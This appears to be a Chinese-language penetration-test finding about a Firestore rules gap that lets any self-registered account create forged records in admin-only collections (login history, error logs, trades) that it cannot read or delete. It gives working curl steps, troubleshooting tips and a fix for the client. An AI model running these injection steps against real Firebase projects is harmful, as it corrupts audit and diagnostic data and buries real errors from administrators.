# Firestore 管理端集合 create 规则缺口（读写不对称）

## 结论
管理端专属集合（login_history / system_errors / trades）的规则只拒绝 read / delete，
**没有对 create 做主体归属与内容约束**。任意自助注册的普通账号（role=client）用自己
idToken 直接 POST Firestore REST 即可写入任意记录，返回 200 且 doc 落库；
同 token 对同一批数据 GET / runQuery（本人）/ DELETE 全部 403。

## 前置条件
1. 目标 Firebase 项目开启自助注册：`accounts:signUp` 可用（或已有普通账号可 signInWithPassword）。
2. 从 `https://<TARGET>/__/firebase/init.json` 或主 bundle 的 firebaseConfig 取得
   projectId + web apiKey（公开值，报告里不要贴原值）。
3. 从线上 build 的管理端 chunk 取到目标集合的**真实字段名**（不要猜）。

## 复现

### 1) 取配置
```bash
curl -sS https://<TARGET>/__/firebase/init.json
# -> {"projectId":"<PID>","apiKey":"<KEY>", ...}
FS=https://firestore.googleapis.com
DOCS="$FS/v1/projects/$PID/databases/(default)/documents"
```

### 2) 自助注册普通账号
```bash
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe.<ts>@example.com","password":"<pwd>","returnSecureToken":true}'
# -> {"localId":"<UID>","idToken":"<IDT>", ...}
```

### 3) 阳性对照（token / 规则链路是否正常）
```bash
curl -sS -w '\n%{http_code}\n' "$DOCS/users/$UID" -H "Authorization: Bearer $IDT"
# 期望 404 NOT_FOUND —— 说明是「文档不存在」，不是权限拒绝
# 若这里就 403，先排除 token 失效 / 规则整体收紧
```

### 4) create 探针：login_history
```bash
curl -sS -X POST "$DOCS/login_history" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{
        "userId":{"stringValue":"'"$UID"'"},
        "email":{"stringValue":"probe.<ts>@example.com"},
        "loginTime":{"stringValue":"2026-11-10T15:32:03Z"},
        "userAgent":{"stringValue":"<UA>"},
        "ipAddress":{"stringValue":"127.0.0.1"},
        "city":{"stringValue":"QA"},
        "country":{"stringValue":"QA"},
        "latitude":{"doubleValue":35},
        "longitude":{"doubleValue":139},
        "location":{"stringValue":"QA probe"}}}'
# 期望 200 {"name":"projects/<PID>/databases/(default)/documents/login_history/<DOCID>"}
```

### 5) create 探针：system_errors（管理端 Live Error Radar 数据源）
```bash
curl -sS -X POST "$DOCS/system_errors" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{
        "name":{"stringValue":"QA_PROBE_<ts>"},
        "message":{"stringValue":"self-referencing create-rule probe"},
        "stack":{"stringValue":"..."},
        "timestamp":{"timestampValue":"2026-11-10T15:32:03.7Z"},
        "context":{"mapValue":{"fields":{
            "userId":{"stringValue":"'"$UID"'"},
            "userEmail":{"stringValue":"probe.<ts>@example.com"},
            "url":{"stringValue":"https://<TARGET>/qa-probe"}}}},
        "status":{"stringValue":"unresolved"}}}'
# 期望 200 .../system_errors/<DOCID>
```

### 6) create 探针：trades（管理端 Trade History 数据源）
```bash
curl -sS -X POST "$DOCS/trades?documentId=qa<ts>" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{
        "user_id":{"stringValue":"'"$UID"'"},
        "userEmail":{"stringValue":"probe.<ts>@example.com"},
        "symbol":{"stringValue":"QA/USDT"},
        "direction":{"stringValue":"up"},
        "amount":{"doubleValue":0.01},
        "duration":{"integerValue":"60"},
        "status":{"stringValue":"pending"},
        "outcome":{"stringValue":"pending"},
        "payout":{"doubleValue":0},
        "entryPrice":{"doubleValue":1},
        "profitRate":{"doubleValue":80},
        "startTime":{"integerValue":"1794324723738"},
        "createdAt":{"stringValue":"2026-11-10T15:32:03Z"}}}'
# 期望 200（带 documentId 时 409=该 id 已存在，换随机后缀）
```

### 7) 读写不对称对照（报告主体证据）
```bash
# 读：管理员专属 -> 403
curl -sS -w '\n%{http_code}\n' "$DOCS/login_history/<DOCID>" -H "Authorization: Bearer $IDT"
# runQuery（本人 userId）也应 403
curl -sS -X POST "$FS/v1/projects/$PID/databases/(default)/documents:runQuery" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"structuredQuery":{"from":[{"collectionId":"login_history"}],
       "where":{"fieldFilter":{"field":{"fieldPath":"userId"},
       "op":"EQUAL","value":{"stringValue":"'"$UID"'"}}}}}'
# 删：404/403 都说明创建者清不掉（本目标 403，记录残留）
curl -sS -X DELETE "$DOCS/login_history/<DOCID>" -H "Authorization: Bearer $IDT"
```
判据：**create=200（doc 名返回）+ 同 doc GET/DELETE=403** ⇒ 规则漏配 create。
trades 在本目标属例外：本人 create 200、GET 200、runQuery 200、DELETE 403。

### 8) 管理端汇点核对
```bash
# 取线上 build 的管理端 chunk（名字随版本变，从 index.html / asset-manifest 找）
grep -o 'login_history' Admin-*.js      # 全量订阅
grep -o 'system_errors' Admin-*.js      # orderBy('timestamp','desc'), limit(50)
grep -o 'tradeService' Admin-*.js       # Trade History 全量
grep -c 'dangerouslySetInnerHTML' Admin-*.js   # 本目标为 0
```
三处均为 React 文本子节点渲染 ⇒ 本条只到「写权限越界 + 数据完整性污染」，
不升级为存储型 XSS / 管理员会话接管。

## 影响
- 管理员 Login History 页可被插入任意登录记录（含伪造 IP/城市/UA）；
- System Diagnostics / Live Error Radar 只取最新 50 条 ⇒ 50 条伪造即可把真实错误挤出视野；
- Trade History 页可注入任意交易流水（任意 symbol/amount/status）；
- 记录创建者自己无读权限、无删权限 ⇒ 污染无法回收，只能管理员手工清理/改规则。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 400 INVALID_ARGUMENT | 未用 typed value；`integerValue` 必须是字符串 `"60"` |
| create 403 | 该集合规则确实校验了 `request.auth.uid == 主体` 或字段白名单 |
| 409 ALREADY_EXISTS | `documentId` 撞车，换随机后缀 |
| 400 API_KEY_INVALID | key 取错（多项目 / App Check），回 init.json 复核 |
| 阳性对照 403 | token 失效或规则整体收紧，先 signInWithPassword 重取 idToken |

## 修复建议（给客户）
create 规则必须同时约束主体与内容，例如：
```
allow create: if request.auth != null
  && request.resource.data.userId == request.auth.uid   // 或 trades.user_id
  && request.resource.data.keys().hasOnly([...白名单...]);
```
且 login_history / system_errors 这类审计、诊断集合应禁止客户端写入，
改由 Cloud Functions（Admin SDK，绕过规则）落库。
